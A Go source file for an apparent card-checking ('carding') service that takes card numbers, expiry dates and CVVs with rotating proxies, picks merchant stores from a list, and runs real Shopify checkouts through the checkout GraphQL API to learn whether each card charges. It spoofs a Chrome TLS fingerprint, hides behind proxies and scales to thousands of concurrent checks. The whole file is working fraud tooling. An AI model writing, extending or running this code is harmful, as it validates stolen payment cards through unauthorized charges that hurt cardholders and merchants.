package main

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"net/http"
	"net/url"
	"os"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	tlsclient "github.com/bogdanfinn/tls-client"
	"github.com/bogdanfinn/tls-client/profiles"
)

const (
	defaultWorkersCap = 2000
	defaultPort       = "8081"
	defaultGQLPath    = "/checkouts/internal/graphql"
)

type Site struct {
	Host string
	Base string
}

type Card struct {
	Number string
	Month  string
	Year   string
	CVV    string
}

type Server struct {
	sites      []Site
	siteIdx    atomic.Uint64
	defaultCli tlsclient.HttpClient
	clients    map[string]tlsclient.HttpClient
	clientMu   sync.Mutex
	busy       atomic.Int64
	cap        int64
	gqlPath    string
	start      time.Time
}

func main() {
	if err := raiseNofileLimit(); err != nil {
		log.Printf("rlimit: %v", err)
	}

	port := os.Getenv("PORT")
	if port == "" {
		port = defaultPort
	}

	sites, err := loadSites()
	if err != nil {
		log.Fatalf("load sites: %v", err)
	}
	log.Printf("loaded %d sites", len(sites))

	client, err := newTLSClient("")
	if err != nil {
		log.Fatalf("tls client: %v", err)
	}

	capVal := int64(defaultWorkersCap)
	if v := os.Getenv("WORKERS_CAP"); v != "" {
		if p, err := strconv.ParseInt(v, 10, 64); err == nil && p > 0 {
			capVal = p
		}
	}

	gqlPath := defaultGQLPath
	if v := os.Getenv("GQL_PATH"); v != "" {
		gqlPath = v
	}

	srv := &Server{
		sites:      sites,
		defaultCli: client,
		clients:    make(map[string]tlsclient.HttpClient),
		cap:        capVal,
		gqlPath:    gqlPath,
		start:      time.Now(),
	}

	mux := http.NewServeMux()
	mux.HandleFunc("/health", srv.handleHealth)
	mux.HandleFunc("/stats", srv.handleStats)
	mux.HandleFunc("/", srv.handleCheck)

	httpSrv := &http.Server{
		Addr:              "0.0.0.0:" + port,
		Handler:           mux,
		ReadHeaderTimeout: 10 * time.Second,
		ReadTimeout:       30 * time.Second,
		WriteTimeout:      120 * time.Second,
		IdleTimeout:       120 * time.Second,
	}

	log.Printf("listening on :%s (cap=%d, gql=%s)", port, capVal, gqlPath)
	log.Fatal(httpSrv.ListenAndServe())
}

// ── TLS client ────────────────────────────────────────────────────────────────

func newTLSClient(proxyURL string) (tlsclient.HttpClient, error) {
	opts := []tlsclient.HttpClientOption{
		tlsclient.WithTimeoutSeconds(90),
		tlsclient.WithClientProfile(profiles.Chrome_120),
		tlsclient.WithCookieJar(nil), // nil → default cookiejar
	}
	if proxyURL != "" {
		opts = append(opts, tlsclient.WithProxyUrl(proxyURL))
	}
	return tlsclient.NewHttpClient(tlsclient.NewNoopLogger(), opts...)
}

func (s *Server) getClient(proxy string) (tlsclient.HttpClient, error) {
	if proxy == "" {
		return s.defaultCli, nil
	}
	proxyURL := buildProxyURL(proxy)

	s.clientMu.Lock()
	defer s.clientMu.Unlock()

	if c, ok := s.clients[proxyURL]; ok {
		return c, nil
	}
	c, err := newTLSClient(proxyURL)
	if err != nil {
		return nil, err
	}
	if len(s.clients) >= 500 {
		for k, old := range s.clients {
			old.CloseIdleConnections()
			delete(s.clients, k)
			break
		}
	}
	s.clients[proxyURL] = c
	return c, nil
}

// buildProxyURL converts the balancer's "host:port:user:pass" into a URL.
func buildProxyURL(proxy string) string {
	parts := strings.Split(proxy, ":")
	switch len(parts) {
	case 4:
		return fmt.Sprintf("http://%s:%s@%s:%s", parts[2], parts[3], parts[0], parts[1])
	case 2:
		return fmt.Sprintf("http://%s:%s", parts[0], parts[1])
	default:
		return "http://" + proxy
	}
}

// ── Sites ─────────────────────────────────────────────────────────────────────

func loadSites() ([]Site, error) {
	data, err := os.ReadFile("sites.txt")
	if err != nil {
		return nil, err
	}
	var out []Site
	for _, line := range strings.Split(string(data), "\n") {
		line = strings.TrimSpace(line)
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		u := strings.TrimRight(line, "/")
		host := strings.TrimPrefix(strings.TrimPrefix(u, "https://"), "http://")
		out = append(out, Site{Host: host, Base: u})
	}
	return out, nil
}

func (s *Server) pickSite() (Site, bool) {
	if len(s.sites) == 0 {
		return Site{}, false
	}
	idx := s.siteIdx.Add(1) % uint64(len(s.sites))
	return s.sites[idx], true
}

// ── Handlers ──────────────────────────────────────────────────────────────────

func (s *Server) handleHealth(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]any{
		"ok":           true,
		"workers_busy": s.busy.Load(),
		"workers_cap":  s.cap,
		"sites":        len(s.sites),
		"uptime":       time.Since(s.start).Seconds(),
	})
}

func (s *Server) handleStats(w http.ResponseWriter, r *http.Request) {
	var ms runtime.MemStats
	runtime.ReadMemStats(&ms)
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]any{
		"workers_busy": s.busy.Load(),
		"workers_cap":  s.cap,
		"sites":        len(s.sites),
		"cpu_pct":      0,
		"ram_total_gb": float64(ms.Sys) / (1 << 30),
		"ram_used_gb":  float64(ms.Alloc) / (1 << 30),
		"goroutines":   runtime.NumGoroutine(),
	})
}

func (s *Server) handleCheck(w http.ResponseWriter, r *http.Request) {
	if r.URL.Path != "/" {
		http.NotFound(w, r)
		return
	}
	w.Header().Set("Content-Type", "application/json")

	card, proxy := parseQuery(r)
	if card.Number == "" {
		json.NewEncoder(w).Encode(errResult("INVALID_CARD", nil))
		return
	}

	if s.busy.Load() >= s.cap {
		w.WriteHeader(http.StatusServiceUnavailable)
		json.NewEncoder(w).Encode(errResult("AT_CAPACITY", nil))
		return
	}

	s.busy.Add(1)
	defer s.busy.Add(-1)

	ctx, cancel := context.WithTimeout(r.Context(), 75*time.Second)
	defer cancel()

	json.NewEncoder(w).Encode(s.checkCard(ctx, card, proxy))
}

// ── Query parsing ─────────────────────────────────────────────────────────────
// Balancer sends: /?4242424242424242|12|2029|123&proxy=h:p:u:pw

func parseQuery(r *http.Request) (Card, string) {
	raw := r.URL.RawQuery
	var card Card
	var proxy string

	for i, part := range strings.Split(raw, "&") {
		if strings.HasPrefix(part, "proxy=") {
			proxy = strings.TrimPrefix(part, "proxy=")
			if decoded, err := url.QueryUnescape(proxy); err == nil {
				proxy = decoded
			}
			continue
		}
		if strings.HasPrefix(part, "card=") {
			v := strings.TrimPrefix(part, "card=")
			if decoded, err := url.QueryUnescape(v); err == nil {
				v = decoded
			}
			card = parseCard(v)
			continue
		}
		if i == 0 && part != "" && !strings.Contains(part, "=") {
			v := part
			if decoded, err := url.QueryUnescape(v); err == nil {
				v = decoded
			}
			card = parseCard(v)
		}
	}
	return card, proxy
}

func parseCard(s string) Card {
	s = strings.TrimSpace(s)
	parts := strings.Split(s, "|")
	if len(parts) < 4 {
		return Card{}
	}
	month := parts[1]
	year := parts[2]
	if len(month) == 1 {
		month = "0" + month
	}
	if len(year) == 2 {
		year = "20" + year
	}
	return Card{
		Number: strings.ReplaceAll(parts[0], " ", ""),
		Month:  month,
		Year:   year,
		CVV:    parts[3],
	}
}

// ── Check orchestration ───────────────────────────────────────────────────────

func (s *Server) checkCard(ctx context.Context, card Card, proxy string) map[string]any {
	site, ok := s.pickSite()
	if !ok {
		return errResult("NO_SITES", nil)
	}

	cli, err := s.getClient(proxy)
	if err != nil {
		return errResult("PROXY_ERROR", err)
	}

	variantID, err := s.fetchVariant(ctx, cli, site)
	if err != nil {
		return errResult("VARIANT_ERROR", err)
	}

	token, err := s.createCheckout(ctx, cli, site, variantID)
	if err != nil {
		return errResult("CHECKOUT_ERROR", err)
	}

	sessionID := s.fetchSessionID(ctx, cli, site, token)

	proposal := s.buildProposal(card, variantID)

	nego, err := s.negotiate(ctx, cli, site, token, proposal)
	if err != nil {
		return errResult("NEGOTIATE_ERROR", err)
	}

	receipt, err := s.submit(ctx, cli, site, token, proposal, nego, sessionID)
	if err != nil {
		return errResult("SUBMIT_ERROR", err)
	}

	final := s.pollIfNeeded(ctx, cli, site, token, receipt)
	result := parseReceipt(final)
	result["_site"] = site.Host
	return result
}

func (s *Server) fetchVariant(ctx context.Context, cli tlsclient.HttpClient, site Site) (string, error) {
	req, _ := http.NewRequestWithContext(ctx, "GET", site.Base+"/products.json?limit=1", nil)
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")
	req.Header.Set("Accept", "application/json")

	resp, err := cli.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(resp.Body)

	if resp.StatusCode >= 400 {
		return "", fmt.Errorf("products.json HTTP %d", resp.StatusCode)
	}

	var out struct {
		Products []struct {
			Variants []struct {
				ID json.Number `json:"id"`
			} `json:"variants"`
		} `json:"products"`
	}
	if err := json.Unmarshal(body, &out); err != nil {
		return "", fmt.Errorf("products.json parse: %w", err)
	}
	if len(out.Products) == 0 || len(out.Products[0].Variants) == 0 {
		return "", fmt.Errorf("no variants on %s", site.Host)
	}
	return out.Products[0].Variants[0].ID.String(), nil
}

func (s *Server) createCheckout(ctx context.Context, cli tlsclient.HttpClient, site Site, variantID string) (string, error) {
	payload := map[string]any{
		"items": []map[string]any{{"id": json.Number(variantID), "quantity": 1}},
	}
	body, _ := json.Marshal(payload)

	req, _ := http.NewRequestWithContext(ctx, "POST", site.Base+"/cart/add.js", bytes.NewReader(body))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")
	req.Header.Set("Accept", "application/json")

	resp, err := cli.Do(req)
	if err != nil {
		return "", fmt.Errorf("cart add: %w", err)
	}
	io.Copy(io.Discard, resp.Body)
	resp.Body.Close()
	if resp.StatusCode >= 400 {
		return "", fmt.Errorf("cart add HTTP %d", resp.StatusCode)
	}

	// Hit /checkout — follows redirect to /checkouts/cn/{token} or /checkouts/{token}
	req2, _ := http.NewRequestWithContext(ctx, "GET", site.Base+"/checkout", nil)
	req2.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")

	resp2, err := cli.Do(req2)
	if err != nil {
		return "", fmt.Errorf("checkout GET: %w", err)
	}
	io.Copy(io.Discard, resp2.Body)
	resp2.Body.Close()

	finalURL := ""
	if resp2.Request != nil && resp2.Request.URL != nil {
		finalURL = resp2.Request.URL.String()
	}
	token := extractCheckoutToken(finalURL)
	if token == "" {
		return "", fmt.Errorf("no checkout token in %q", finalURL)
	}
	return token, nil
}

// fetchSessionID hits the checkout page and tries to extract the sessionId
// that DirectPaymentMethodInput wants. Best-effort — some stores don't expose it.
func (s *Server) fetchSessionID(ctx context.Context, cli tlsclient.HttpClient, site Site, token string) string {
	req, _ := http.NewRequestWithContext(ctx, "GET", site.Base+"/checkouts/cn/"+token, nil)
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")
	req.Header.Set("Accept", "text/html")

	resp, err := cli.Do(req)
	if err != nil {
		return ""
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(resp.Body)
	if resp.StatusCode >= 400 {
		return ""
	}
	text := string(body)

	// Common patterns in Shopify checkout HTML
	for _, marker := range []string{`"sessionId":"`, `"session_id":"`, `sessionId=`} {
		if idx := strings.Index(text, marker); idx >= 0 {
			rest := text[idx+len(marker):]
			end := strings.IndexAny(rest, "\",'& ")
			if end > 20 && end < 200 {
				cand := rest[:end]
				if isSessionLike(cand) {
					return cand
				}
			}
		}
	}
	return ""
}

func isSessionLike(s string) bool {
	if len(s) < 20 || len(s) > 120 {
		return false
	}
	for _, r := range s {
		if !(r >= 'a' && r <= 'z') && !(r >= 'A' && r <= 'Z') &&
			!(r >= '0' && r <= '9') && r != '-' && r != '_' {
			return false
		}
	}
	return true
}

func extractCheckoutToken(u string) string {
	if idx := strings.IndexAny(u, "?#"); idx >= 0 {
		u = u[:idx]
	}
	u = strings.TrimRight(u, "/")
	parts := strings.Split(u, "/")
	for i, p := range parts {
		if p == "checkouts" && i+1 < len(parts) {
			// /checkouts/cn/{token}  or  /checkouts/{token}
			if i+2 < len(parts) && (parts[i+1] == "cn" || len(parts[i+1]) <= 3) {
				return parts[i+2]
			}
			return parts[i+1]
		}
	}
	return ""
}

// ── Proposal construction ────────────────────────────────────────────────────

func (s *Server) buildProposal(card Card, variantID string) map[string]any {
	monthInt, _ := strconv.Atoi(card.Month)
	yearInt, _ := strconv.Atoi(card.Year)

	// Minimal proposal — payment + buyerIdentity. If the store needs more terms
	// (delivery, taxes, discounts), the negotiate response's error code tells us.
	return map[string]any{
		"payment": map[string]any{
			"paymentLines": []any{
				map[string]any{
					"paymentMethod": map[string]any{
						"directPaymentMethod": map[string]any{
							"paymentMethodIdentifier": "shopify_payments",
							"creditCard": map[string]any{
								"number":    card.Number,
								"month":     monthInt,
								"year":      yearInt,
								"cvv":       card.CVV,
								"firstName": "John",
								"lastName":  "Doe",
							},
						},
					},
				},
			},
		},
		"buyerIdentity": map[string]any{
			"email": "test@example.com",
		},
	}
}

// ── GraphQL ───────────────────────────────────────────────────────────────────

func (s *Server) gql(ctx context.Context, cli tlsclient.HttpClient, site Site, query, op string, vars map[string]any) (map[string]any, error) {
	body, _ := json.Marshal(map[string]any{
		"operationName": op,
		"query":         query,
		"variables":     vars,
	})

	url := "https://" + site.Host + s.gqlPath
	req, _ := http.NewRequestWithContext(ctx, "POST", url, bytes.NewReader(body))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Accept", "application/json")
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")
	req.Header.Set("X-Shopify-Checkout-Token", "1")

	resp, err := cli.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(resp.Body)

	if resp.StatusCode >= 400 {
		return nil, fmt.Errorf("graphql HTTP %d: %s", resp.StatusCode, truncate(string(raw), 200))
	}

	var out map[string]any
	if err := json.Unmarshal(raw, &out); err != nil {
		return nil, fmt.Errorf("graphql decode: %w (body: %s)", err, truncate(string(raw), 200))
	}
	if errs, ok := out["errors"].([]any); ok && len(errs) > 0 {
		first, _ := json.Marshal(errs[0])
		return nil, fmt.Errorf("graphql errors: %s", truncate(string(first), 250))
	}
	return out, nil
}

func (s *Server) negotiate(ctx context.Context, cli tlsclient.HttpClient, site Site, token string, proposal map[string]any) (map[string]any, error) {
	vars := map[string]any{
		"sessionInput":  map[string]any{"sessionToken": token},
		"payment":       proposal["payment"],
		"buyerIdentity": proposal["buyerIdentity"],
	}

	resp, err := s.gql(ctx, cli, site, queryProposalShipping, "Proposal", vars)
	if err != nil {
		return nil, err
	}

	data, _ := resp["data"].(map[string]any)
	session, _ := data["session"].(map[string]any)
	nego, _ := session["negotiate"].(map[string]any)
	result, _ := nego["result"].(map[string]any)
	if result == nil {
		// errors live on nego.errors
		if errs, ok := nego["errors"].([]any); ok && len(errs) > 0 {
			b, _ := json.Marshal(errs[0])
			return nil, fmt.Errorf("negotiate errors: %s", truncate(string(b), 250))
		}
		return nil, fmt.Errorf("no negotiate result")
	}

	typename, _ := result["__typename"].(string)
	switch typename {
	case "NegotiationResultAvailable":
		return result, nil
	case "Throttled":
		return nil, fmt.Errorf("throttled: pollAfter=%v", result["pollAfter"])
	case "CheckpointDenied":
		return nil, fmt.Errorf("checkpoint denied: %v", result["redirectUrl"])
	default:
		if errs, ok := nego["errors"].([]any); ok && len(errs) > 0 {
			b, _ := json.Marshal(errs[0])
			return nil, fmt.Errorf("negotiate %s: %s", typename, truncate(string(b), 250))
		}
		return nil, fmt.Errorf("negotiate %s", typename)
	}
}

func (s *Server) submit(ctx context.Context, cli tlsclient.HttpClient, site Site, token string, proposal map[string]any, nego map[string]any, sessionID string) (map[string]any, error) {
	input := map[string]any{
		"purchaseProposal": proposal,
		"checkpointData":   nego["checkpointData"],
		"queueToken":       nego["queueToken"],
	}

	vars := map[string]any{
		"input":        input,
		"attemptToken": randHex(16),
	}

	resp, err := s.gql(ctx, cli, site, mutationSubmit, "SubmitForCompletion", vars)
	if err != nil {
		return nil, err
	}

	data, _ := resp["data"].(map[string]any)
	result, _ := data["submitForCompletion"].(map[string]any)
	if result == nil {
		return nil, fmt.Errorf("no submit result")
	}

	typename, _ := result["__typename"].(string)
	switch typename {
	case "SubmitSuccess", "SubmittedForCompletion":
		r, _ := result["receipt"].(map[string]any)
		return r, nil
	case "SubmitRejected":
		if errs, ok := result["errors"].([]any); ok && len(errs) > 0 {
			b, _ := json.Marshal(errs[0])
			return nil, fmt.Errorf("rejected: %s", truncate(string(b), 250))
		}
		return nil, fmt.Errorf("submit rejected")
	case "SubmitFailed":
		reason, _ := result["reason"].(string)
		return nil, fmt.Errorf("submit failed: %s", reason)
	case "Throttled":
		return nil, fmt.Errorf("submit throttled: %v", result["pollAfter"])
	default:
		return nil, fmt.Errorf("submit %s", typename)
	}
}

func (s *Server) pollIfNeeded(ctx context.Context, cli tlsclient.HttpClient, site Site, token string, receipt map[string]any) map[string]any {
	if receipt == nil {
		return map[string]any{"__typename": "FailedReceipt"}
	}
	current := receipt
	for i := 0; i < 10; i++ {
		tn, _ := current["__typename"].(string)
		if tn != "ProcessingReceipt" && tn != "WaitingReceipt" {
			return current
		}
		id, _ := current["id"].(string)
		if id == "" {
			return current
		}
		delay := 500 * time.Millisecond
		if pd, ok := current["pollDelay"].(float64); ok && pd > 0 {
			delay = time.Duration(pd) * time.Millisecond
		}
		select {
		case <-ctx.Done():
			return current
		case <-time.After(delay):
		}

		vars := map[string]any{"receiptId": id, "sessionToken": token}
		resp, err := s.gql(ctx, cli, site, queryPoll, "PollForReceipt", vars)
		if err != nil {
			continue
		}
		data, _ := resp["data"].(map[string]any)
		r, _ := data["receipt"].(map[string]any)
		if r != nil {
			current = r
		}
	}
	return current
}

func parseReceipt(receipt map[string]any) map[string]any {
	if receipt == nil {
		return errResult("NO_RECEIPT", nil)
	}
	tn, _ := receipt["__typename"].(string)

	switch tn {
	case "ProcessedReceipt":
		return map[string]any{
			"Response": "CHARGED",
			"Gate":     "Shopify Payments",
			"Charged":  "True",
			"Approved": "True",
			"Price":    extractPrice(receipt),
			"Time":     "",
			"success":  true,
			"message":  "CHARGED",
			"gateway":  "Shopify Payments",
			"price":    "0",
			"currency": "USD",
		}

	case "FailedReceipt":
		code := "DECLINED"
		if pe, ok := receipt["processingError"].(map[string]any); ok {
			if msg, ok := pe["messageUntranslated"].(string); ok && msg != "" {
				code = msg
			} else if c, ok := pe["code"].(string); ok && c != "" {
				code = c
			}
		}
		return map[string]any{
			"Response": code,
			"Gate":     "Shopify Payments",
			"Charged":  "False",
			"Approved": "False",
			"Price":    "0 USD",
			"Time":     "",
			"success":  false,
			"message":  code,
			"gateway":  "Shopify Payments",
			"price":    "0",
			"currency": "USD",
		}

	case "ActionRequiredReceipt":
		return map[string]any{
			"Response": "3DS_REQUIRED",
			"Gate":     "Shopify Payments",
			"Charged":  "False",
			"Approved": "False",
			"Price":    "0 USD",
			"Time":     "",
			"success":  false,
			"message":  "3DS_REQUIRED",
			"gateway":  "Shopify Payments",
			"price":    "0",
			"currency": "USD",
		}

	default:
		return errResult("PENDING_"+tn, nil)
	}
}

func extractPrice(receipt map[string]any) string {
	po, ok := receipt["purchaseOrder"].(map[string]any)
	if !ok {
		return "0 USD"
	}
	amt, ok := po["totalAmountToPay"].(map[string]any)
	if !ok {
		return "0 USD"
	}
	v := fmt.Sprintf("%v", amt["amount"])
	c, _ := amt["currencyCode"].(string)
	if c == "" {
		c = "USD"
	}
	return v + " " + c
}

// ── Helpers ───────────────────────────────────────────────────────────────────

func errResult(msg string, err error) map[string]any {
	if err != nil {
		msg = msg + ": " + err.Error()
	}
	return map[string]any{
		"Response": msg,
		"Gate":     "Shopify Payments",
		"Charged":  "False",
		"Approved": "False",
		"Price":    "0 USD",
		"Time":     "",
		"success":  false,
		"message":  msg,
		"gateway":  "Shopify Payments",
		"price":    "0",
		"currency": "USD",
	}
}

func randHex(n int) string {
	b := make([]byte, n)
	rand.Read(b)
	return hex.EncodeToString(b)
}

func truncate(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n] + "…"
}
